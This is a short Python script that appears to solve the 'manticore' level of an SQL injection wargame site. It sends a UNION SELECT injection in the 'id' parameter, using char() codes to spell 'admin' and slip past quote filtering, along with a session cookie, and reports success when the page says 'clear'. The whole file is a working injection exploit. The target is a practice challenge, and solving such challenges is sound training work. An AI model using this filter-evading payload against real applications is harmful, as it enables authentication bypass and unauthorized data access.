import requests

url = "https://los.rubiya.kr/chall/manticore_f88f07d899ad0fc8738fe3aaacff9974.php"

res = requests.get(url, params={
    'id': "' union select char(97, 100, 109, 105, 110)--",
    'pw': "a"
}, cookies={'PHPSESSID': '162bkd3sg78lfq6ie2d4f7rdk1'})

if "clear" in res.text.lower():
    print("> Success")